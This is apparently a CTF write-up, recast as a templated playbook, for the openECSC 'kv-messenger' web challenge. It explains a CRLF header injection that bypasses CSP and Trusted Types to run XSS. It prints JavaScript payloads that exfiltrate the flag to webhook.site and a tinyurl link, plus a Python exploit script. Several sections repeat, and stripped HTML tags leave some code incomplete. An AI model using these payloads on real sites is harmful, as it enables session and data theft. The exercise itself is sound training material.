# kv-messenger

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EE3A231B6E42FDA8`
> Repository: ZebaLive/ctf-writeups
> Original path: docs/2025/openecsc/web/kv-messenger/writeup.md
> Source: https://github.com/ZebaLive/ctf-writeups/blob/dbf15d82f8ec91bab6a2e1198691d8cfe38a7516/docs/2025/openecsc/web/kv-messenger/writeup.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

This challenge requires bypassing a strict CSP policy that enforces Trusted Types and only allows same-origin scripts. The solution exploits: 1. CRLF injection in the filename parameter of /download to inject arbitrary HTTP headers 2. Content-Type header injection to serve stored messages as application/javascript instead of HTML 3. Same-origin script loading via to bypass Trusted Types restrictions (CSP allows script-src 'self') 4. 88-byte response truncation workaround using URL shorteners to fit the XSS payload within the limited response body The attack chain: Store JS payload → CRLF inject Content-Type header → Load as same-origin script in victim page → Exfiltrate flag.

## Concept

Reproduce the documented solution for kv-messenger and recover the flag.

## Objective

Reproduce the documented solution for kv-messenger and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 4/4 snippets parsed; none executed.

## Indicators

- Initial Recon
- The CSP Wall
- Finding the CRLF Injection
- Finding the CRLF Injection (command 2)

## Tools

python

## Phases

### recon: Initial Recon

The challenge presents a simple key-value message storage application. Users can store messages and download them as HTML files. There's also a /flag endpoint that requires a secret cookie (which the bot has). Goal: XSS the bot to steal its cookie and fetch /flag. First roadblock? This CSP: Translation: "No inline scripts, no eval(), no external scripts, and you MUST use Trusted Types." Cool cool cool... 😅

```text
default-src 'self'; 
script-src 'self'; 
script-src-elem 'self'; 
base-uri 'none'; 
object-src 'none'; 
frame-ancestors 'none'; 
frame-src 'none'; 
require-trusted-types-for 'script';
```

### analysis: The CSP Wall

The application wraps user messages in HTML: I can inject HTML like , but CSP blocks inline event handlers. Even if I could inject , CSP requires Trusted Types, making it nearly impossible. Dead end #1: Direct HTML injection with inline scripts ❌

```python
def generateHtmlMessage(uuid: str) -> str:
    return f'Message (UUIDv4: {uuid})>{content}'
```

### exploitation: Finding the CRLF Injection

The /download endpoint has an interesting vulnerability in line 154: The filename parameter is user-controlled and not sanitized. This means I can inject CRLF characters (\r\n) to add arbitrary HTTP headers! Key insight: I can inject Content-Type: application/javascript to make the browser interpret our message content as JavaScript instead of HTML! But wait... CSP still blocks scripts from non-'self' origins. How does this help?

```python
headers = [ { 'Content-Disposition': f'attachment; filename="{filename}.html"' } ]
```

### exploitation: Finding the CRLF Injection (command 2)

The /download endpoint has an interesting vulnerability in line 154: The filename parameter is user-controlled and not sanitized. This means I can inject CRLF characters (\r\n) to add arbitrary HTTP headers! Key insight: I can inject Content-Type: application/javascript to make the browser interpret our message content as JavaScript instead of HTML! But wait... CSP still blocks scripts from non-'self' origins. How does this help?

```python
filename = 'test"\r\nX-Custom: injected'
# Results in:
# Content-Disposition: attachment; filename="test"
# X-Custom: injected.html"
```

### analysis: The "Aha!" Moment

Here's the trick: same-origin script loading! The CSP policy allows script-src 'self', which means scripts loaded from the same origin are trusted. If I: 1. Store JavaScript code as a message 2. Use CRLF injection to serve it with Content-Type: application/javascript 3. Load it via in another message The browser sees it as a legitimate same-origin script and executes it! 🎉 Three-stage attack: The 88-Byte Problem Now for the fun part. My initial JavaScript payload was: Length: 127 bytes Problem:

Documented artifact:
Message 1 (JS payload) → CRLF inject Content-Type → Load via  in Message 2 → Bot visits Message 2 → JS executes → Flag stolen

### analysis: The "Aha!" Moment (command 2)

Here's the trick: same-origin script loading! The CSP policy allows script-src 'self', which means scripts loaded from the same origin are trusted. If I: 1. Store JavaScript code as a message 2. Use CRLF injection to serve it with Content-Type: application/javascript 3. Load it via in another message The browser sees it as a legitimate same-origin script and executes it! 🎉 Three-stage attack: The 88-Byte Problem Now for the fun part. My initial JavaScript payload was: Length: 127 bytes Problem:

```javascript
fetch("/flag").then(r=>r.text()).then(d=>location="https://webhook.site/8b78691f-3d1f-4ca1-bcaa-0bcb344a8508?f="+d)
```

### analysis: The "Aha!" Moment (command 3)

Here's the trick: same-origin script loading! The CSP policy allows script-src 'self', which means scripts loaded from the same origin are trusted. If I: 1. Store JavaScript code as a message 2. Use CRLF injection to serve it with Content-Type: application/javascript 3. Load it via in another message The browser sees it as a legitimate same-origin script and executes it! 🎉 Three-stage attack: The 88-Byte Problem Now for the fun part. My initial JavaScript payload was: Length: 127 bytes Problem:

Documented artifact:
Message (UUIDv4: xxxxxxxx-...)>x

### exploitation: Solution Script

The exploit works as follows: 1. Store JS payload with a short message (just "x") to keep the base HTML small 2. CRLF injection the Content-Type: application/javascript header via the filename parameter 3. Create HTML message that breaks out of the tag and loads our JS via 4. Send to bot and wait for the exfiltrated flag Full exploit: exploit.py

```python
# Store JavaScript as message
r = requests.post(f"{TARGET}/message", json={"value": "x"})
uuid = r.json()['uuid']

# CRLF injection to serve as JavaScript
js = 'fetch("/flag").then(r=>r.json()).then(d=>location="//tinyurl.com/2te9sk4y?f="+d.value)'
filename = f'x"\r\nContent-Type: application/javascript\r\n\r\n{js}'

# Create HTML that loads the JS
script_src = f"http://localhost:8000/download?uuid={uuid}&filename={urllib.parse.quote(filename)}"
html = f''
r = requests.post(f"{TARGET}/message", json={"value": html})
html_uuid = r.json()['uuid']

# Send to bot
bot_url = f"http://localhost:8000/download?uuid={html_uuid}&view=True"
requests.post(f"{TARGET}/report", json={"url": bot_url})
```

## Source

- Repository: `ZebaLive/ctf-writeups`
- Path: `docs/2025/openecsc/web/kv-messenger/writeup.md`
- Commit: `dbf15d82f8ec91bab6a2e1198691d8cfe38a7516`
- URL: https://github.com/ZebaLive/ctf-writeups/blob/dbf15d82f8ec91bab6a2e1198691d8cfe38a7516/docs/2025/openecsc/web/kv-messenger/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
